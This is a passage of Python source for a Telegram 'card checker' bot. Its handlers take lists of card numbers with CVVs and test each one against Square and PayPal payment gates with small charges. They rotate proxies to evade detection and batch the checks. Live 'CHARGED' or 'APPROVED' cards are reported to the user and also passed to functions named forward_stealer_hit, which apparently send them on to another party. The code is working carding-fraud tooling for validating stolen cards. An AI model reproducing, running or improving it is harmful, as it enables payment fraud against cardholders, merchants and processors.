            f"{ui_head('Cancelled', E_WARN)}\n\n{ui_note('No changes saved')}",
            parse_mode="HTML",
        )
        return
    if not text or len(text) > 256 or any(ch.isspace() for ch in text):
        await message.reply(
            f"{ui_head('Invalid Address', E_FAIL)}\n\n{ui_note('Send a single wallet address or /cancel')}",
            parse_mode="HTML",
        )
        return
    data = await state.get_data()
    key = str(data.get("pay_key") or "")
    if key not in {k for k, _ in _PAYMENT_METHODS}:
        await state.finish()
        return
    settings = await asyncio.to_thread(get_settings)
    wallets = dict(settings.get("wallets") or {})
    wallets[key] = text
    await asyncio.to_thread(set_setting, "wallets", wallets)
    pm = dict(settings.get("payment_methods") or {})
    pm.setdefault(key, True)
    await asyncio.to_thread(set_setting, "payment_methods", pm)
    await state.finish()
    settings = await asyncio.to_thread(get_settings)
    label = dict(_PAYMENT_METHODS).get(key, key)
    await message.reply(
        f"{ui_head('Wallet Saved', E_OK)}\n\n"
        f"{ui_kv('Method', label, mono=False)}\n"
        f"{ui_kv('Address', text)}\n\n"
        + _payment_panel_text(settings),
        parse_mode="HTML",
        reply_markup=_payment_panel_markup(settings),
    )


# ── Square gate (/sq, /msq) — admins / owners only ───────────────────────────

def _sq_label(result: dict | None) -> str:
    c = sq_gate.classify(result)
    return {"charged": "CHARGED", "approved": "APPROVED",
            "declined": "DECLINED"}.get(c, "ERROR")


def _sq_hit(label: str) -> bool:
    return label in ("CHARGED", "APPROVED")


def _sq_clean_response(result: dict | None) -> str:
    if not isinstance(result, dict):
        return "No processor response"
    msg = str(result.get("message") or result.get("response") or "").strip()
    code = str(result.get("code") or "").strip()
    flag = str(result.get("result") or "").lower()
    if flag in ("error", "unknown") and not code:
        return "No processor response"
    if msg and code:
        return f"{msg} | code: {code}"
    if msg:
        return msg
    if code:
        return f"code: {code}"
    http = result.get("http")
    return f"HTTP {http}" if http else "No processor response"


def _sq_check_one(card: str, proxy_urls: list[str], max_retries: int = 3) -> dict:
    """Blocking: check one card through Square, rotating proxies on retries.

    Site-error responses (gc-flash error with no processor code) are retried
    up to max_retries times (3 retries = 4 attempts total) before reporting
    'No processor response'.
    """
    last: dict = {}
    for attempt in range(max_retries + 1):
        proxy = proxy_urls[attempt % len(proxy_urls)] if proxy_urls else None
        try:
            res = sq_gate.run_check(card, proxy)
        except Exception as e:
            res = {"status": "error", "message": str(e) or "Error",
                   "response": str(e) or "Error", "code": "", "http": 0,
                   "elapsed": 0}
        last = res
        if _sq_label(res) != "ERROR":
            return res
        if not sq_gate.should_retry(res) or attempt >= max_retries:
            break
        time.sleep(0.5)
    return last


def _sq_rs(card: str, label: str, resp: str, bi: dict, elapsed_ms: int = 0) -> dict:
    return {
        "card": card,
        "status": label,
        "response": resp,
        "price": "$0.01",
        "gate": "Square",
        "time": f"{elapsed_ms}ms" if elapsed_ms else "",
        "bin_info": bi or {},
    }


def _sq_result_html(card: str, label: str, resp: str, bi: dict, user,
                    elapsed_ms: int = 0) -> str:
    out_resp = html.escape(str(resp)[:200])
    b6 = html.escape(str(bi.get("bin", "") or card[:6]))
    scheme = html.escape(str(bi.get("scheme", "Unknown")).upper())
    btype = html.escape(str(bi.get("type", "Unknown")).upper())
    bank = html.escape(str(bi.get("bank", "Unknown")))
    country = html.escape(_country_name(bi.get("country", "Unknown")))
    cflag_html = _country_flag_html(bi)
    status_icon = E_HIT_OK if _sq_hit(label) else E_HIT_BAD
    who = _checked_by_html(user)
    elapsed = _ms_to_sec(str(elapsed_ms)) if elapsed_ms else "—"
    return (
        f"{ui_head('Square', E_GATE)}\n\n"
        f"{ui_kv('Card', card)}\n"
        f"{ui_kv('Status', f'<code>{label}</code> {status_icon}', mono=False)}\n"
        f"{ui_kv('Response', f'<code>{out_resp}</code>', mono=False)}\n\n"
        f"{ui_kv('BIN', f'{b6} - {scheme} - {btype}')}\n"
        f"{ui_kv('Bank', bank)}\n"
        f"{ui_kv('Country', f'{country}{cflag_html}', mono=False)}\n\n"
        f"{ui_kv('Time', elapsed)}\n"
        f"{ui_kv('Checked by', who, mono=False)}"
    )


async def _notify_sq_hit(message: types.Message, card: str, label: str,
                         resp: str, bi: dict, elapsed_ms: int = 0) -> None:
    try:
        rs = _sq_rs(card, label, resp, bi, elapsed_ms)
        hit_msg = None
        for _ in range(3):
            try:
                hit_msg = await message.reply(
                    _sq_result_html(card, label, resp, bi, message.from_user, elapsed_ms),
                    parse_mode="HTML", disable_web_page_preview=True)
                break
            except RetryAfter as e:
                await asyncio.sleep(float(
                    getattr(e, "timeout", None)
                    or getattr(e, "retry_after", None) or 2.0))
            except Exception:
                break
        if hit_msg is not None:
            await _pin_quietly(message.bot, _chat_id(message), hit_msg)
        await forward_stealer_hit(
            message.bot, card, rs, message.from_user.username or "",
            gate="Square", pin_approved=True)
    except Exception:
        pass


async def sq_handler(message: types.Message):
    if not message.from_user or not await _is_staff(message.from_user.id):
        return
    if not get_settings().get("bot_enabled", True):
        await message.reply(
            f"{ui_head('Square', E_FAIL)}\n\n{ui_note('Bot is currently OFF')} {E_WARN}",
            parse_mode="HTML",
        )
        return
    args = (message.text or "").split(maxsplit=1)
    raw = args[1].strip() if len(args) > 1 else ""
    card_data = sq_gate.parse_card_input(raw)
    if not card_data:
        await message.reply(
            f"<b>Square {E_GATES_D}\n{SEP}\n"
            f"𝗨𝘀𝗮𝗴𝗲 • <code> /sq CC|MM|YY|CVV </code></b>",
            parse_mode="HTML",
        )
        return
    card = raw
    uid = message.from_user.id
    proxies_raw = await _proxy_candidates_raw_async(uid)
    proxy_urls = [p for p in (format_proxy(p) for p in proxies_raw) if p]
    if not proxy_urls:
        await message.reply(
            f"{ui_head('Square', E_WARN)}\n\n"
            f"{ui_note('Add proxy with /proxy')}",
            parse_mode="HTML",
        )
        return
    lock = _get_user_lock(uid)
    if lock.locked():
        await message.reply(
            f"{ui_head('Square', E_WARN)}\n\n"
            f"{ui_note('A check is already running - please wait')} {E_LOADING}",
            parse_mode="HTML",
        )
        return
    async with lock:
        status_msg = await message.reply(
            f"{ui_head('Square', E_DIAMOND)}\n\n"
            f"{ui_kv('Card', card)}\n\nStatus : Checking... {E_CHECKING}",
            parse_mode="HTML",
        )
        bin_task = asyncio.create_task(lookup_bin_info(card_data["number"]))
        try:
            res = await _safe_heavy(
                "sq", _sq_check_one, card, proxy_urls, timeout=240.0,
            )
            label = _sq_label(res)
            resp = _sq_clean_response(res)
            elapsed_ms = int(res.get("elapsed") or 0) if isinstance(res, dict) else 0
            try:
                bi = await asyncio.wait_for(bin_task, timeout=5.0) or {}
            except Exception:
                bi = {}
                bin_task.cancel()
            user = message.from_user
            await status_msg.edit_text(
                _sq_result_html(card, label, resp, bi, user, elapsed_ms),
                parse_mode="HTML", disable_web_page_preview=True,
            )
            if _sq_hit(label):
                await _pin_quietly(message.bot, _chat_id(message), status_msg)
                _spawn_background(forward_stealer_hit(
                    message.bot, card, _sq_rs(card, label, resp, bi, elapsed_ms),
                    user.username or "", gate="Square", pin_approved=True))
        except asyncio.TimeoutError:
            bin_task.cancel()
            await status_msg.edit_text(
                f"{ui_head('Square', E_WARN)}\n\n"
                f"{ui_note('Check timed out - try again')}",
                parse_mode="HTML",
            )
        except Exception as e:
            bin_task.cancel()
            await status_msg.edit_text(
                f"{ui_head('Square', E_FAIL)}\n\n{ui_kv('Error', _safe_err(e, 200))}",
                parse_mode="HTML",
            )


# ── PayPal gate (/pp, /mpp) — admins / owners only ──────────────────────────

def _pp_label(result: dict | None) -> str:
    c = pp_gate.classify(result)
    return {"charged": "CHARGED", "approved": "APPROVED",
            "declined": "DECLINED"}.get(c, "ERROR")


def _pp_hit(label: str) -> bool:
    return label in ("CHARGED", "APPROVED")


def _pp_clean_response(result: dict | None) -> str:
    if not isinstance(result, dict):
        return "No processor response"
    label = _pp_label(result)
    reason = str(result.get("reason") or result.get("message") or
                 result.get("response") or "").strip()
    if label == "CHARGED":
        if reason and not reason.lower().startswith("unknown"):
            return f"Success | {reason}"
        return "Success"
    if label == "APPROVED":
        if reason and not reason.lower().startswith("unknown"):
            return f"Approved | {reason}"
        return "Approved"
    if label == "DECLINED":
        return reason or "Declined"
    msg = reason or str(result.get("response") or "").strip()
    low = msg.lower()
    if msg and low not in ("unknown", "error", "unknown processor response"):
        return msg
    return "No processor response"


class _PPProxyRotator:
    """Hand out a different saved proxy for every card attempt."""

    def __init__(self, proxy_urls: list[str]):
        self._urls = list(proxy_urls)
        self._index = 0
        self._lock = threading.Lock()

    def next(self) -> str | None:
        with self._lock:
            if not self._urls:
                return None
            proxy = self._urls[self._index % len(self._urls)]
            self._index += 1
            return proxy


def _pp_check_one(card: str, proxy_urls: list[str], max_retries: int = 3,
                  proxy_rotator: _PPProxyRotator | None = None) -> dict:
    """Blocking: PayPal check with strict proxy rotation and 3 retries on error."""
    last: dict = {}
    for attempt in range(max_retries + 1):
        if proxy_rotator is not None:
            proxy = proxy_rotator.next()
        else:
            proxy = proxy_urls[attempt % len(proxy_urls)] if proxy_urls else None
        try:
            res = pp_gate.run_check(card, proxy)
        except Exception as e:
            res = {"status": "ERROR", "code": "", "reason": str(e) or "Error",
                   "message": str(e) or "Error", "response": str(e) or "Error",
                   "http": 0, "elapsed": 0}
        last = res
        if _pp_label(res) != "ERROR":
            return res
        if not pp_gate.should_retry(res) or attempt >= max_retries:
            break
        time.sleep(0.5)
    return last


def _pp_rs(card: str, label: str, resp: str, bi: dict, elapsed_ms: int = 0) -> dict:
    return {
        "card": card,
        "status": label,
        "response": resp,
        "price": "$10",
        "gate": "PayPal",
        "time": f"{elapsed_ms}ms" if elapsed_ms else "",
        "bin_info": bi or {},
    }


def _pp_result_html(card: str, label: str, resp: str, bi: dict, user,
                    elapsed_ms: int = 0) -> str:
    out_resp = html.escape(str(resp)[:200])
    b6 = html.escape(str(bi.get("bin", "") or card[:6]))
    scheme = html.escape(str(bi.get("scheme", "Unknown")).upper())
    btype = html.escape(str(bi.get("type", "Unknown")).upper())
    bank = html.escape(str(bi.get("bank", "Unknown")))
    country = html.escape(_country_name(bi.get("country", "Unknown")))
    cflag_html = _country_flag_html(bi)
    status_icon = E_HIT_OK if _pp_hit(label) else E_HIT_BAD
    who = _checked_by_html(user)
    elapsed = _ms_to_sec(str(elapsed_ms)) if elapsed_ms else "—"
    return (
        f"{ui_head('PayPal', E_GATE)}\n\n"
        f"{ui_kv('Card', card)}\n"
        f"{ui_kv('Status', f'<code>{label}</code> {status_icon}', mono=False)}\n"
        f"{ui_kv('Response', f'<code>{out_resp}</code>', mono=False)}\n\n"
        f"{ui_kv('BIN', f'{b6} - {scheme} - {btype}')}\n"
        f"{ui_kv('Bank', bank)}\n"
        f"{ui_kv('Country', f'{country}{cflag_html}', mono=False)}\n\n"
        f"{ui_kv('Time', elapsed)}\n"
        f"{ui_kv('Checked by', who, mono=False)}"
    )


async def _notify_pp_hit(message: types.Message, card: str, label: str,
                         resp: str, bi: dict, elapsed_ms: int = 0) -> None:
    try:
        rs = _pp_rs(card, label, resp, bi, elapsed_ms)
        hit_msg = None
        for _ in range(3):
            try:
                hit_msg = await message.reply(
                    _pp_result_html(card, label, resp, bi, message.from_user, elapsed_ms),
                    parse_mode="HTML", disable_web_page_preview=True)
                break
            except RetryAfter as e:
                await asyncio.sleep(float(
                    getattr(e, "timeout", None)
                    or getattr(e, "retry_after", None) or 2.0))
            except Exception:
                break
        if hit_msg is not None:
            await _pin_quietly(message.bot, _chat_id(message), hit_msg)
        await forward_stealer_hit(
            message.bot, card, rs, message.from_user.username or "",
            gate="PayPal", pin_approved=True)
    except Exception:
        pass


async def pp_handler(message: types.Message):
    if not message.from_user or not await _is_staff(message.from_user.id):
        return
    if not get_settings().get("bot_enabled", True):
        await message.reply(
            f"{ui_head('PayPal', E_FAIL)}\n\n{ui_note('Bot is currently OFF')} {E_WARN}",
            parse_mode="HTML",
        )
        return
    args = (message.text or "").split(maxsplit=1)
    raw = args[1].strip() if len(args) > 1 else ""
    card_data = pp_gate.parse_card_input(raw)
    if not card_data:
        await message.reply(
            f"<b>PayPal {E_GATES_D}\n{SEP}\n"
            f"𝗨𝘀𝗮𝗴𝗲 • <code> /pp CC|MM|YY|CVV </code></b>",
            parse_mode="HTML",
        )
        return
    card = raw
    uid = message.from_user.id
    proxies_raw = await _proxy_candidates_raw_async(uid)
    proxy_urls = [p for p in (format_proxy(p) for p in proxies_raw) if p]
    if not proxy_urls:
        await message.reply(
            f"{ui_head('PayPal', E_WARN)}\n\n"
            f"{ui_note('Add proxy with /proxy')}",
            parse_mode="HTML",
        )
        return
    lock = _get_user_lock(uid)
    if lock.locked():
        await message.reply(
            f"{ui_head('PayPal', E_WARN)}\n\n"
            f"{ui_note('A check is already running - please wait')} {E_LOADING}",
            parse_mode="HTML",
        )
        return
    async with lock:
        status_msg = await message.reply(
            f"{ui_head('PayPal', E_DIAMOND)}\n\n"
            f"{ui_kv('Card', card)}\n\nStatus : Checking... {E_CHECKING}",
            parse_mode="HTML",
        )
        bin_task = asyncio.create_task(lookup_bin_info(card_data["number"]))
        proxy_rotator = _PPProxyRotator(proxy_urls)
        try:
            res = await _safe_heavy(
                "pp", _pp_check_one, card, proxy_urls,
                proxy_rotator=proxy_rotator, timeout=300.0,
            )
            label = _pp_label(res)
            resp = _pp_clean_response(res)
            elapsed_ms = int(res.get("elapsed") or 0) if isinstance(res, dict) else 0
            try:
                bi = await asyncio.wait_for(bin_task, timeout=5.0) or {}
            except Exception:
                bi = {}
                bin_task.cancel()
            user = message.from_user
            await status_msg.edit_text(
                _pp_result_html(card, label, resp, bi, user, elapsed_ms),
                parse_mode="HTML", disable_web_page_preview=True,
            )
            if _pp_hit(label):
                await _pin_quietly(message.bot, _chat_id(message), status_msg)
                _spawn_background(forward_stealer_hit(
                    message.bot, card, _pp_rs(card, label, resp, bi, elapsed_ms),
                    user.username or "", gate="PayPal", pin_approved=True))
        except asyncio.TimeoutError:
            bin_task.cancel()
            await status_msg.edit_text(
                f"{ui_head('PayPal', E_WARN)}\n\n"
                f"{ui_note('Check timed out - try again')}",
                parse_mode="HTML",
            )
        except Exception as e:
            bin_task.cancel()
            await status_msg.edit_text(
                f"{ui_head('PayPal', E_FAIL)}\n\n{ui_kv('Error', _safe_err(e, 200))}",
                parse_mode="HTML",
            )


async def mpp_handler(message: types.Message):
    if not message.from_user or not await _is_staff(message.from_user.id):
        return
    if not get_settings().get("bot_enabled", True):
        await message.reply(
            f"{ui_head('Mass PayPal', E_FAIL)}\n\n{ui_note('Bot is currently OFF')} {E_WARN}",
            parse_mode="HTML",
        )
        return
    args = (message.text or "").split(maxsplit=1)
    mass_limit = await asyncio.to_thread(_get_mass_limit)
    if len(args) > 1 and args[1].strip():
        source_text = args[1].strip()
    elif message.reply_to_message and message.reply_to_message.document:
        source_text = await _read_reply_document_text(message)
    else:
        await message.reply(
            f"<b>Mass PayPal {E_GATES_D}\n{SEP}\n"
            f"𝗨𝘀𝗮𝗴𝗲 • <code> /mpp CC|MM|YY|CVV Or File </code></b>",
            parse_mode="HTML",
        )
        return
    cards, truncated = extract_cards_from_text(source_text, limit=mass_limit)
    if not cards:
        await message.reply(
            f"{ui_head('Mass PayPal', E_FAIL)}\n\n{ui_note('No valid cards found')}",
            parse_mode="HTML",
        )
        return
    uid = message.from_user.id
    proxies_raw = await _proxy_candidates_raw_async(uid)
    proxy_urls = [p for p in (format_proxy(p) for p in proxies_raw) if p]
    if not proxy_urls:
        await message.reply(
            f"{ui_head('Mass PayPal', E_WARN)}\n\n{ui_note('Add proxy with /proxy')}",
            parse_mode="HTML",
        )
        return
    lock = _get_user_lock(uid)
    if lock.locked():
        await message.reply(
            f"{ui_head('Mass PayPal', E_LOADING)}\n\n"
            f"{ui_note('A check is already running. Wait for it to finish')}",
            parse_mode="HTML",
        )
        return
    _msh_stop_flags[uid] = False
    stop_kb = _msh_stop_button(uid)

    def _head(idx, total, charged, approved, declined, errors, last_resp, icon):
        pct = int(idx / total * 100) if total else 0
        safe_resp = html.escape((last_resp or "")[:120])
        return (
            f"{ui_head('Mass PayPal', E_MASS)}\n\n"
            f"{ui_kv('Total', f'{idx}/{total}{TAB}- {pct}%')}\n"
            f"{ui_kv('Charged', charged)}\n"
            f"{ui_kv('Approved', approved)}\n"
            f"{ui_kv('Declined', declined)}\n"
            f"{ui_kv('Errors', errors)}\n\n"
            f"{ui_kv('Response', f'<code>{safe_resp}</code>', mono=False)} {icon}"
        )

    async with lock:
        total = len(cards)
        status_msg = await message.reply(
            _head(0, total, 0, 0, 0, 0, "-", E_LOADING),
            parse_mode="HTML", reply_markup=stop_kb,
        )
        charged = approved = declined = errors = 0
        rows: list[str] = []
        hit_rows: list[str] = []
        mass_hits: list[tuple[str, dict]] = []
        done = 0
        resp = ""
        icon = E_LOADING
        proxy_rotator = _PPProxyRotator(proxy_urls)

        async def _check_one(i: int, card: str) -> dict:
            card_proxies = (proxy_urls[i % len(proxy_urls):]
                            + proxy_urls[:i % len(proxy_urls)])
            try:
                return await _safe_heavy(
                    "pp", _pp_check_one, card, card_proxies,
                    proxy_rotator=proxy_rotator, timeout=360.0,
                )
            except asyncio.TimeoutError:
                return {"status": "ERROR", "reason": "Timed out", "code": "", "http": 0, "elapsed": 0}
            except Exception as e:
                return {"status": "ERROR", "reason": _safe_err(e, 120), "code": "", "http": 0, "elapsed": 0}

        batch_size = 3
        indexed_cards = list(enumerate(cards))
        for batch_start in range(0, total, batch_size):
            if _msh_stop_flags.get(uid):
                break
            batch = indexed_cards[batch_start:batch_start + batch_size]
            tasks = [asyncio.create_task(_check_one(i, card)) for i, card in batch]
            _msh_tasks[uid] = tasks
            batch_results = await asyncio.gather(*tasks, return_exceptions=True)
            _msh_tasks.pop(uid, None)
            for (i, card), res in zip(batch, batch_results):
                if isinstance(res, Exception):
                    res = {"status": "ERROR", "reason": str(res), "code": "", "http": 0, "elapsed": 0}
                label = _pp_label(res)
                resp = _pp_clean_response(res)
                elapsed_ms = int(res.get("elapsed") or 0) if isinstance(res, dict) else 0
                icon = E_OK if _pp_hit(label) else E_FAIL
                done += 1
                rows.append(f"{done}. {card} | {label} | {resp}")
                if label == "CHARGED":
                    charged += 1
                if _pp_hit(label):
                    if label == "APPROVED":
                        approved += 1
                    hit_rows.append(rows[-1])
                    try:
                        bi = await lookup_bin_info(card)
                    except Exception:
                        bi = {}
                    mass_hits.append((card, _pp_rs(card, label, resp, bi, elapsed_ms)))
                    _spawn_background(_notify_pp_hit(
                        message, card, label, resp, bi, elapsed_ms))
                elif label == "DECLINED":
                    declined += 1
                else:
                    errors += 1
            if _claim_progress_edit_slot():
                try:
                    await asyncio.wait_for(status_msg.edit_text(
                        _head(done, total, charged, approved, declined, errors,
                              resp, icon),
                        parse_mode="HTML", reply_markup=stop_kb,
                    ), timeout=_PROGRESS_EDIT_TIMEOUT)
                except Exception:
                    pass

        await forward_stealer_mass_hits(
            message.bot, mass_hits, message.from_user.username or "", gate="PayPal")

        stopped = _msh_stop_flags.pop(uid, False)
        processed = len(rows)
        pct = int(processed / total * 100) if total else 0
        uname = (f"@{message.from_user.username}" if message.from_user.username
                 else html.escape(message.from_user.first_name or "User"))
        done_icon = E_WARN if stopped else E_OK
        try:
            await status_msg.edit_text(
                f"{ui_head('Mass PayPal Results', done_icon)}\n\n"
                f"{ui_kv('Total', f'{processed}/{total}{TAB}- {pct}%')}\n"
                f"{ui_kv('Charged', charged)}\n"
                f"{ui_kv('Approved', approved)}\n"
                f"{ui_kv('Declined', declined)}\n"
                f"{ui_kv('Errors', errors)}\n\n"
                f"{ui_kv('Checked by', uname, mono=False)}",
                parse_mode="HTML",
            )
        except Exception:
            pass

        async def _send_pp_file(title: str, icon_: str, fname: str, lines: list[str]) -> None:
            if not lines:
                return
            note = "Note: stopped by user.\n" if stopped else ""
            if truncated:
                note += f"Note: input exceeded limit, only first {mass_limit} cards processed.\n"
            body = (f"Mass PayPal Results\n{title}\nProcessed: {processed}/{total}\n"
                    f"Count: {len(lines)}\n" + note + "\n" + "\n".join(lines))
            bio = io.BytesIO(body.encode("utf-8", errors="ignore"))
            bio.name = f"@jsonchkbot_{fname}.txt"
            try:
                await message.reply_document(
                    types.InputFile(bio),
                    caption=f"{ui_head(title, icon_)}\n\n<b>Cards</b> : <code>{len(lines)}</code>",
                    parse_mode="HTML",
                )
            except Exception:
                logger.exception("mpp: failed to send %s file", fname)

        await _send_pp_file("PayPal Hits", E_MSH_CHARGED, "pp_hits", hit_rows)
        await _send_pp_file("All PayPal Results", E_MSH_FULL, "pp_all", rows)


async def msq_handler(message: types.Message):
    if not message.from_user or not await _is_staff(message.from_user.id):
        return
    if not get_settings().get("bot_enabled", True):
        await message.reply(
            f"{ui_head('Mass Square', E_FAIL)}\n\n{ui_note('Bot is currently OFF')} {E_WARN}",
            parse_mode="HTML",
        )
        return
    args = (message.text or "").split(maxsplit=1)
    mass_limit = await asyncio.to_thread(_get_mass_limit)
    if len(args) > 1 and args[1].strip():
        source_text = args[1].strip()
    elif message.reply_to_message and message.reply_to_message.document:
        source_text = await _read_reply_document_text(message)
    else:
        await message.reply(
            f"<b>Mass Square {E_GATES_D}\n{SEP}\n"
            f"𝗨𝘀𝗮𝗴𝗲 • <code> /msq CC|MM|YY|CVV Or File </code></b>",
            parse_mode="HTML",
        )
        return
    cards, truncated = extract_cards_from_text(source_text, limit=mass_limit)
    if not cards:
        await message.reply(
            f"{ui_head('Mass Square', E_FAIL)}\n\n{ui_note('No valid cards found')}",
            parse_mode="HTML",
        )
        return
    uid = message.from_user.id
    proxies_raw = await _proxy_candidates_raw_async(uid)
    proxy_urls = [p for p in (format_proxy(p) for p in proxies_raw) if p]
    if not proxy_urls:
        await message.reply(
            f"{ui_head('Mass Square', E_WARN)}\n\n{ui_note('Add proxy with /proxy')}",
            parse_mode="HTML",
        )
        return
    lock = _get_user_lock(uid)
    if lock.locked():
        await message.reply(
            f"{ui_head('Mass Square', E_LOADING)}\n\n"
            f"{ui_note('A check is already running. Wait for it to finish')}",
            parse_mode="HTML",
        )
        return
    _msh_stop_flags[uid] = False
    stop_kb = _msh_stop_button(uid)

    def _head(idx, total, charged, approved, declined, errors, last_resp, icon):
        pct = int(idx / total * 100) if total else 0
        safe_resp = html.escape((last_resp or "")[:120])
        return (
            f"{ui_head('Mass Square', E_MASS)}\n\n"
            f"{ui_kv('Total', f'{idx}/{total}{TAB}- {pct}%')}\n"
            f"{ui_kv('Charged', charged)}\n"
            f"{ui_kv('Approved', approved)}\n"
            f"{ui_kv('Declined', declined)}\n"
            f"{ui_kv('Errors', errors)}\n\n"
            f"{ui_kv('Response', f'<code>{safe_resp}</code>', mono=False)} {icon}"
        )

    async with lock:
        total = len(cards)
        status_msg = await message.reply(
            _head(0, total, 0, 0, 0, 0, "-", E_LOADING),
            parse_mode="HTML", reply_markup=stop_kb,
        )
        charged = approved = declined = errors = 0
        rows: list[str] = []
        hit_rows: list[str] = []
        mass_hits: list[tuple[str, dict]] = []
        done = 0
        resp = ""
        icon = E_LOADING

        async def _check_one(i: int, card: str) -> dict:
            card_proxies = (proxy_urls[i % len(proxy_urls):]
                            + proxy_urls[:i % len(proxy_urls)])
            try:
                return await _safe_heavy(
                    "sq", _sq_check_one, card, card_proxies, timeout=300.0,
                )
            except asyncio.TimeoutError:
                return {"status": "error", "message": "Timed out", "http": 0}
            except Exception as e:
                return {"status": "error", "message": _safe_err(e, 120), "http": 0}

        batch_size = 3
        indexed_cards = list(enumerate(cards))
        for batch_start in range(0, total, batch_size):
            if _msh_stop_flags.get(uid):
                break
            batch = indexed_cards[batch_start:batch_start + batch_size]
            tasks = [asyncio.create_task(_check_one(i, card)) for i, card in batch]
            _msh_tasks[uid] = tasks
            batch_results = await asyncio.gather(*tasks, return_exceptions=True)
            _msh_tasks.pop(uid, None)
            for (i, card), res in zip(batch, batch_results):
                if isinstance(res, Exception):
                    res = {"status": "error", "message": str(res), "http": 0}
                label = _sq_label(res)
                resp = _sq_clean_response(res)
                elapsed_ms = int(res.get("elapsed") or 0) if isinstance(res, dict) else 0
                icon = E_OK if _sq_hit(label) else E_FAIL
                done += 1
                rows.append(f"{done}. {card} | {label} | {resp}")
                if label == "CHARGED":
                    charged += 1
                if _sq_hit(label):
                    if label == "APPROVED":
                        approved += 1
                    hit_rows.append(rows[-1])
                    try:
                        bi = await lookup_bin_info(card)
                    except Exception:
                        bi = {}
                    mass_hits.append((card, _sq_rs(card, label, resp, bi, elapsed_ms)))
                    _spawn_background(_notify_sq_hit(
                        message, card, label, resp, bi, elapsed_ms))
                elif label == "DECLINED":
                    declined += 1
                else:
                    errors += 1
            if _claim_progress_edit_slot():
                try:
                    await asyncio.wait_for(status_msg.edit_text(
                        _head(done, total, charged, approved, declined, errors,
                              resp, icon),
                        parse_mode="HTML", reply_markup=stop_kb,
                    ), timeout=_PROGRESS_EDIT_TIMEOUT)
                except Exception:
                    pass

        await forward_stealer_mass_hits(
            message.bot, mass_hits, message.from_user.username or "", gate="Square")

        stopped = _msh_stop_flags.pop(uid, False)
        processed = len(rows)
        pct = int(processed / total * 100) if total else 0
        uname = (f"@{message.from_user.username}" if message.from_user.username
                 else html.escape(message.from_user.first_name or "User"))
        done_icon = E_WARN if stopped else E_OK
        try:
            await status_msg.edit_text(
                f"{ui_head('Mass Square Results', done_icon)}\n\n"
                f"{ui_kv('Total', f'{processed}/{total}{TAB}- {pct}%')}\n"
                f"{ui_kv('Charged', charged)}\n"
                f"{ui_kv('Approved', approved)}\n"
                f"{ui_kv('Declined', declined)}\n"
                f"{ui_kv('Errors', errors)}\n\n"
                f"{ui_kv('Checked by', uname, mono=False)}",
                parse_mode="HTML",
            )
        except Exception:
            pass

        async def _send_sq_file(title: str, icon_: str, fname: str, lines: list[str]) -> None:
            if not lines:
                return
            note = "Note: stopped by user.\n" if stopped else ""
            if truncated:
                note += f"Note: input exceeded limit, only first {mass_limit} cards processed.\n"
            body = (f"Mass Square Results\n{title}\nProcessed: {processed}/{total}\n"
                    f"Count: {len(lines)}\n" + note + "\n" + "\n".join(lines))
            bio = io.BytesIO(body.encode("utf-8", errors="ignore"))
            bio.name = f"@jsonchkbot_{fname}.txt"
            try:
                await message.reply_document(
                    types.InputFile(bio),
                    caption=f"{ui_head(title, icon_)}\n\n<b>Cards</b> : <code>{len(lines)}</code>",
                    parse_mode="HTML",
                )
            except Exception:
                logger.exception("msq: failed to send %s file", fname)

        await _send_sq_file("Square Hits", E_MSH_CHARGED, "sq_hits", hit_rows)
        await _send_sq_file("All Square Results", E_MSH_FULL, "sq_all", rows)


# ── Feedback (/f) ─────────────────────────────────────────────────────────

_FEEDBACK_CHANNEL = ALLOWED_GROUP

def _feedback_html(message: types.Message) -> str:
    try:
        ht = message.html_text
    except Exception:
        return html.escape((message.text or "").split(maxsplit=1)[-1].strip())
    if ht.startswith("/f"):
        ht = ht[2:].lstrip()
    return ht.strip()

_pending_feedbacks: dict[str, dict] = {}

async def f_handler(message: types.Message):
    if not await _require_plan(message):
        return

    args = message.text.split(maxsplit=1) if message.text else []
    text = args[1].strip() if len(args) > 1 else ""
    reply = message.reply_to_message

    if not reply or not reply.photo:
        await message.reply(
            f"{ui_head('𝗙𝗘𝗘𝗗𝗕𝗔𝗖𝗞', E_WARN)}\n\n"
            f"{ui_note('Reply to a photo with <code>/f your text</code>.')}",
            parse_mode="HTML",
        )
        return

    if not text:
        await message.reply(
            f"{ui_head('𝗙𝗘𝗘𝗗𝗕𝗔𝗖𝗞', E_WARN)}\n\n"
            f"{ui_note('Wrong usage. Send the text with the command:')}\n"
            f"<code>/f your feedback here</code>",
            parse_mode="HTML",
        )
        return

    user = message.from_user
    uname = f"@{user.username}" if user.username else html.escape(user.first_name or "User")
    photo_id = reply.photo[-1].file_id
    text_html = _feedback_html(message)

    from datetime import datetime, timezone
    date_str = datetime.now(timezone.utc).strftime("%d %b %Y")

    from_name = html.escape(user.first_name or "User")
    from_line = f"{from_name} · {uname}"
    preview_caption = (
        f"{ui_head('𝗙𝗘𝗘𝗗𝗕𝗔𝗖𝗞', E_LOADING)}\n\n"
        f"{ui_kv('𝗙𝗿𝗼𝗺', from_line, mono=False)}\n"
        f"{ui_kv('𝗗𝗮𝘁𝗲', date_str)}\n"
        f"{ui_kv('𝗨𝗜𝗗', user.id)}\n"
        f"{ui_kv('𝗦𝘁𝗮𝘁𝘂𝘀', '𝗣𝗘𝗡𝗗𝗜𝗡𝗚')}\n\n"
        f"{text_html}"
    )

    approve_kb = {"inline_keyboard": [
        [
            {
                "text": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲",
                "callback_data": f"fb:ok:{user.id}:{message.message_id}",
                "style": "success",
            },
            {
                "text": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲",
                "callback_data": f"fb:no:{user.id}:{message.message_id}",
                "style": "danger",
            },
        ]
    ]}

    fb_key = f"{user.id}:{message.message_id}"
    _pending_feedbacks[fb_key] = {
        "text": text_html,
        "uname": uname,
        "first_name": html.escape(user.first_name or "User"),
        "date": date_str,
        "photo_id": photo_id,
    }

    delivered = 0
    for owner in OWNER_IDS:
        try:
            await message.bot.send_photo(
                owner,
                photo=photo_id,
                caption=preview_caption,
                parse_mode="HTML",
                reply_markup=approve_kb,
            )
            delivered += 1
        except Exception:
            logger.exception("feedback: failed to notify owner %s", owner)
    if delivered:
        await message.reply(
            f"{ui_head('𝗙𝗘𝗘𝗗𝗕𝗔𝗖𝗞', E_OK)}\n\n"
            f"{ui_note('Sent. Waiting for owner approval.')}",
            parse_mode="HTML",
        )
    else:
        await message.reply(
            f"{ui_head('𝗙𝗘𝗘𝗗𝗕𝗔𝗖𝗞', E_FAIL)}\n\n"
            f"{ui_note('Could not deliver the feedback.')}",
            parse_mode="HTML",
        )

